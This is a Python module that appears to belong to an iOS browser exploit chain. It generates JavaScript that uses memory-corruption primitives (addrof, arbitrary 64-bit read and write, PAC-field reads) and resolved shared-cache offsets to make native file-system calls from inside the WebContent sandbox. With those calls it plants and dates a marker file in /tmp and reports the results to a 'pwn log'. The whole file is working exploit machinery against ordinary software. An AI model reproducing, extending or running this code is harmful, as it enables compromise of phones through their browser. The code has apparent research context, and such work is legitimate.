#!/usr/bin/env python3
"""marker.py -- the native-call demo: round-trip primitives + a known-name plant.

Three documents, all built only from `offsets.resolve()` + `prims.NativeCall`
plans and rendered by `emit.row()` (no cache address is typed here):

  RT  stat64("/etc/hosts") -> mkstemp("/tmp/XXXXXX") -> _write(3) ->
      _open(path, O_RDONLY|O_CLOEXEC) -> _read(4)          the file-io round-trip
  MK  _open("/tmp/afr-<nonce>", O_CREAT|O_WRONLY) -> stat64(path)
                                                           the marker / plant
  V3  stat64("/tmp/afr", BUF prefilled with a sentinel) -> _open(O_CREAT|
      O_WRONLY|O_TRUNC) -> stat64("/tmp/afr", BUF)         read-first-then-write
  G   g_stat64 g_open g_mkstemp g_write                    gate-only reads:
      st2 / full qword / PAC field per slot, no plant, no trigger
  VG  G then V3, one document                              the combined run:
      the four gate verdicts and the marker timeline from ONE draw

V3 is the v3 marker: it reads the path *before* writing it, so the same
document shows the file absent (sentinel intact), created, and dated -- the
two `st_birthtime` reads (`+0x50`) decoded to `YYYY-MM-DDTHH:MM:SSZ`.  A
prefix of the timeline is what `summary()` prints for the pwn log.

Why _open and not mkstemp for the marker: mkstemp REQUIRES the six-X template
and replaces the name; it is the only creator whose product is re-openable
(mode 0600).  A marker wants a KNOWN name, so it uses site-N _open with the
path in the ut header (<=15 bytes).  Its mode is 000 (x2 is pinned to 1), but
stat64 is by path, so the marker is still stat-able and the host can list it.

    import marker
    rows, batches = marker.build(table, nonce="7f3a11")
"""
from __future__ import annotations

import re
import sys
from pathlib import Path

_HERE = str(Path(__file__).resolve().parent)
if _HERE not in sys.path:
    sys.path.insert(0, _HERE)
import emit     # noqa: E402
import timefmt  # noqa: E402

WRITE_FILL = 0x5A5A5A5A5A5A5A5A      # RESEARCH.md §4.2.3 used 0x5a

# --- v3: read-first-then-write marker ----------------------------------------
V3_PATH = "/tmp/afr"                 # fixed name: the demo timeline is the point
# (RC4's STAT rows in sitea.py stat /etc/hosts instead -- read-allowed in the
# WebContent sandbox and exists before/after, RESEARCH.md §4.4.3 Q3/Q4-D2.)
V3_OPEN = 0x601                      # O_WRONLY|O_CREAT|O_TRUNC (x2 pinned = 1)
V3_SENT = 0x5A5A5A5A5A5A5A5A         # prefill sentinel; kernel writes over it
V3_TAGS = ("st_before", "op", "stat_again")
# t8: the full ut+8 qword post-trigger (the planted terminator qword -- 0x100
# for an 8-byte path; RESEARCH.md §4.4.3 Q4).  emit.row appends it before xe on
# every direct-mode row.
V3_FIELDS = ("tag", "gate", "chg", "birth", "mtime", "size", "mode",
             "uid", "gid", "biso", "miso", "t8", "xe")

# --- G: the four gate-only rows ---------------------------------------------
# One row per slot the V3 document depends on: stat64 (both stat rows), open
# (the write row), mkstemp (the creator whose target is libsystem_c, so a
# different subcache than the other three) and write (the fd class the RT
# batch uses).  Gate-only means read-only: the row reads the slot and reports
# (st2, qword, PAC) -- it plants nothing and fires nothing.
GATE_SYMS = ("_stat64", "_open", "_mkstemp", "_write")
GATE_TAG = {"_stat64": "g_stat64", "_open": "g_open",
            "_mkstemp": "g_mkstemp", "_write": "g_write"}
G_TAGS = tuple(GATE_TAG[s] for s in GATE_SYMS)

_ISO_RE = re.compile(r"^\d{4}-\d{2}-\d{2}T\d{2}:\d{2}:\d{2}Z$")


def marker_path(nonce: str) -> str:
    p = "/tmp/afr-" + nonce
    if len(p.encode()) > 15:
        raise ValueError("site-N marker name must be <=15 bytes: %r" % p)
    return p


def v3_stat_report(base=emit.BUF):
    """stat64 fields for a v3 row, decoded page-side when the path existed.

    `C` is the sentinel+changed flag the row's `post` sets: 1 iff any of the
    three measured qwords moved.  Absent -> every field is 'n', never a
    sentinel artefact passed off as data.

    The struct is read through the T2 JS ELEMENTS, not read64Any (RESEARCH.md §4.4.3
    Q2 follow-up, Guava gqterm001/002): element i of T2 IS the qword at
    B+8i -- T2[0] = +0x00 (dev/mode/nlink), T2[6] = +0x30 (mtime sec),
    T2[10] = +0x50 (birth sec), T2[12] = +0x60 (size) -- and a JS element read
    needs no IndexingHeader, while read64Any(B+0x30/0x50/0x60) must retarget V
    onto raw stat qwords and stand on the raw qword below each, which fails the
    plausible-header guard on the device: R(B) worked only because T2's own
    header at B-8 is a real one, so birth/mtime/size/biso/miso booked 'n'.

    X.bits() (the f() inverse, F8/U8 union) converts each element bit-exactly.
    Every stat64 field reported here is < 2^52 on the probe paths, so no qword
    can be a NaN pattern and JSC's double-array hole semantics (a NaN element
    reads back as undefined) cannot bite; the typeof guard (in _v3_changed,
    which binds the guarded BigInts Q0/Q6/Q10/Q12 this report reads) still
    turns such an element into 'n' instead of canon-NaN bits.
    """
    q0, mt, bi, sz = "Q0", "Q6", "Q10", "Q12"
    return [
        ("chg", "CH"),
        ("birth", "dec(CH?%s:null)" % bi),
        ("mtime", "dec(CH?%s:null)" % mt),
        ("size", "dec(CH?%s:null)" % sz),
        ("mode", "g16(CH?%s:null,32)" % q0),
        # the OWNER context (RESEARCH.md): W_OK's answer depends on
        # st_uid/st_gid vs the renderer's 501 -- T2[2] = B+0x10 carries
        # st_uid (low 32) and st_gid (high 32)
        ("uid", "dec(CH?(X.bits(T2[2])&0xffffffffn):null)"),
        ("gid", "dec(CH?(X.bits(T2[2])>>32n):null)"),
        ("biso", "iso(CH?%s:null)" % bi),
        ("miso", "iso(CH?%s:null)" % mt),
    ]


def _v3_prefill():
    """Prefill the 144-byte struct with the sentinel (18 qwords, page-side)."""
    return ("var SN=0x%xn;"
            "for(var i=0;i<18;i++){if(!V(B+8n*BigInt(i),SN))return J({e:'sf'});}"
            % V3_SENT)


def _v3_changed():
    """changed = 1 iff qword0, st_birthtime or st_size moved off the sentinel.

    Element form of the same measured qwords (see v3_stat_report): the
    sentinel double is subnormal, so X.bits() reads it back exactly, and the
    typeof guard makes an undefined (NaN-hole) element count as UNCHANGED
    instead of manufacturing a change from canon-NaN bits.  The guarded
    BigInts are bound once here (Q0/Q6/Q10/Q12 = the struct qwords at
    B+0x00/0x30/0x50/0x60) and the report expressions reuse them -- the row
    is a 2048-byte command, so the guard is paid for once, not per field.
    Q6 (mtime) is part of CH (RESEARCH.md: a mtime-only change
    must not read as CH=0 with every field 'n').
    """
    sets = ",".join("Q%d=(typeof T2[%d]==='number'?X.bits(T2[%d]):null)"
                    % (i, i, i) for i in (0, 6, 10, 12))
    return ("var Q0,Q6,Q10,Q12;%s;"
            "var CH=((Q0!==SN)||(Q6!==SN)||(Q10!==SN)||(Q12!==SN))?1:0;" % sets)


def v3_stat_row(tag, nc, table, path: str, run: str, fill=None):
    return emit.row(tag, nc.stat64(path.encode(), emit.BUF), table, btag=run,
                    report=v3_stat_report(), extra_body=_v3_prefill(),
                    post=_v3_changed(), fill=fill)


GATE_FIELDS = ("tag", "st2", "qword", "pac", "xe")


def parse_gate(text):
    """'g_stat64:st2:qword:pac[:xe]' -> dict (one gate-only row, one symbol)."""
    if not isinstance(text, str):
        return {}
    s = text
    if s.startswith('{"v":"'):
        s = s[6:-2] if s.endswith('"}') else s[6:]
    return dict(zip(GATE_FIELDS, s.split(":")))


def parse_verdict(text):
    """'tag:gate:chg:birth:mtime:size:mode:biso:miso[:xe]' -> dict."""
    if not isinstance(text, str):
        return {}
    s = text
    if s.startswith('{"v":"'):
        s = s[6:-2] if s.endswith('"}') else s[6:]
    return dict(zip(V3_FIELDS, s.split(":")))


def _iso(d: dict, iso_key: str, epoch_key: str) -> str:
    s = d.get(iso_key) or ""
    if _ISO_RE.match(s):
        return s                       # page-side decode, extended
    basic = timefmt.iso_extended(s)
    if basic:
        return basic                   # page-side decode, ISO-8601 basic
    try:
        return timefmt.iso_utc(int(d.get(epoch_key, "")))
    except (TypeError, ValueError):
        return "?"                     # truncated / absent


def _mode(d: dict) -> str:
    m = d.get("mode") or "?"
    return m if m.startswith("0x") or m == "?" else "0x" + m


def summary(cmd: dict, path: str = V3_PATH) -> list[str]:
    """The three-line before/after timeline, from the document's verdicts."""
    b = parse_verdict(cmd.get("st_before"))
    o = parse_verdict(cmd.get("op"))
    a = parse_verdict(cmd.get("stat_again"))
    before = b.get("chg") == "1"
    after = a.get("chg") == "1"
    op_path = o.get("path") or path

    if not b:
        l1 = "st_before  (no verdict)"
    elif not before:
        l1 = "st_before  absent (sentinel intact)"
    else:
        l1 = ("st_before  present birthtime=%s size=%s mode=%s"
              % (_iso(b, "biso", "birth"), b.get("size", "?"), _mode(b)))

    if not o:
        l2 = "open       (no verdict)"
    else:
        l2 = ("open       %s O_CREAT|O_WRONLY|O_TRUNC -> %s"
              % (op_path, "created" if not before else "truncated"))

    if not a:
        l3 = "st_after   (no verdict)"
    elif not after:
        l3 = "st_after   absent (sentinel intact: _open did not land)"
    else:
        l3 = ("st_after   birthtime=%s size=%s mode=%s mtime=%s"
              % (_iso(a, "biso", "birth"), a.get("size", "?"),
                 _mode(a), _iso(a, "miso", "mtime")))
    return [l1, l2, l3]


def summary_text(cmd: dict, path: str = V3_PATH) -> str:
    return "\n".join(summary(cmd, path))


def build(table, nonce: str, run: str = "lc2", v3_path: str = V3_PATH):
    """-> ({tag: js}, [(batch, [tag, ...]), ...])"""
    nc = emit.page_bound(table)
    rows = {}

    # ---- RT: the round-trip, in the proven order (fd 3 first, then fd 4) ----
    rows["st_hosts"] = emit.row(
        "st_hosts", nc.stat64(b"/etc/hosts", emit.BUF), table,
        report=emit.stat_report(), btag=run)

    rows["mk_temp"] = emit.row(
        "mk_temp", nc.mkstemp(b"/tmp/XXXXXX"), table, btag=run,
        report=[("path", "asc(R(u))+asc(R(u+8n))"),
                ("cnt", "g32(R(u+0x28n),0)")],
        post="window.__NCP=[R(u),R(u+8n)];")

    rows["wr_5a"] = emit.row(
        "wr_5a", nc.write(3, emit.Sym("h"), 1), table, fill=WRITE_FILL, btag=run,
        report=[("cnt", "g32(R(u+0x28n),0)")])

    rows["op_ro"] = emit.row(
        "op_ro", nc.direct("_open", b"/tmp/XXXXXX", 0x1000000), table, btag=run,
        overrides={"u+0x0": "P1", "u+0x8": "P2"},
        pre=("var P1=window.__NCP?window.__NCP[0]:null,"
             "P2=window.__NCP?window.__NCP[1]:null;"
             "if(P1==null)return J({e:'np'});"),
        report=[("path", "asc(P1)+asc(P2)"),
                ("cnt", "g32(R(u+0x28n),0)")])

    rows["rd_5a"] = emit.row(
        "rd_5a", nc.read(4, emit.BUF2), table, btag=run,
        extra_body=("var T4=mk(24),B2=read64Any(addrof(T4)+8n);"
                    "if(!B2)return J({e:'b2'});var q0=R(B2);"),
        report=[("byte", "g16(R(B2),0)"),
                ("chg", "q0===R(B2)?0:1")])

    # ---- MK: the known-name plant, then the stat that dates it ----
    name = marker_path(nonce)
    rows["mk_marker"] = emit.row(
        "mk_marker", nc.open_path(name.encode(), 0x601), table, btag=run,
        report=[("path", "asc(R(u))+asc(R(u+8n))"),
                ("cnt", "g32(R(u+0x28n),0)")])

    rows["st_marker"] = emit.row(
        "st_marker", nc.stat64(name.encode(), emit.BUF), table, btag=run,
        report=emit.stat_report_compact())

    # ---- V3: read-first-then-write, three rows in ONE document ----
    # (a) stat64 before the path exists: the buffer keeps its sentinel and
    #     changed = 0; (b) _open creates/truncates it; (c) stat64 again: the
    #     kernel overwrites the buffer, changed = 1, and the birthtime is the
    #     instant _open ran.
    rows["st_before"] = v3_stat_row("st_before", nc, table, v3_path, run)
    rows["op"] = emit.row(
        "op", nc.open_path(v3_path.encode(), V3_OPEN), table, btag=run,
        report=[("path", "asc(R(u))+asc(R(u+8n))"),
                ("cnt", "g32(R(u+0x28n),0)")])
    rows["stat_again"] = v3_stat_row("stat_again", nc, table, v3_path, run)

    # ---- G: gate the four slots the V3 document depends on ----------------
    # GATE-ONLY rows: no plant, no trigger, no syscall -- each reads its live
    # slot and reports (st2, full qword, PAC field).  One symbol per row keeps
    # the whole 64-bit qword inside the page's verdict budget, so a gate that
    # resolves but is not PAC-signed is visible rather than guessed at.
    for sym in GATE_SYMS:
        rows[GATE_TAG[sym]] = emit.read_row(GATE_TAG[sym], table, [sym], btag=run)

    return rows, [("RT", ["st_hosts", "mk_temp", "wr_5a", "op_ro", "rd_5a"]),
                  ("MK", ["mk_marker", "st_marker"]),
                  ("V3", list(V3_TAGS)),
                  ("G", list(G_TAGS)),
                  # one draw carries both: the four gate rows first, then the
                  # marker.  A draw (fresh WebContent + the page's pool) is the
                  # scarce resource; the beacon carries each verdict untruncated.
                  ("VG", list(G_TAGS) + list(V3_TAGS))]


if __name__ == "__main__":
    import offsets
    t = offsets.resolve("iPhone99,11", "24A446")
    rows, batches = build(t, "7f3a11")
    print("harness", len(emit.HARNESS))
    for tag, js in rows.items():
        print("%-10s %d" % (tag, len(js)))
    for b, tags in batches:
        print(b, tags)
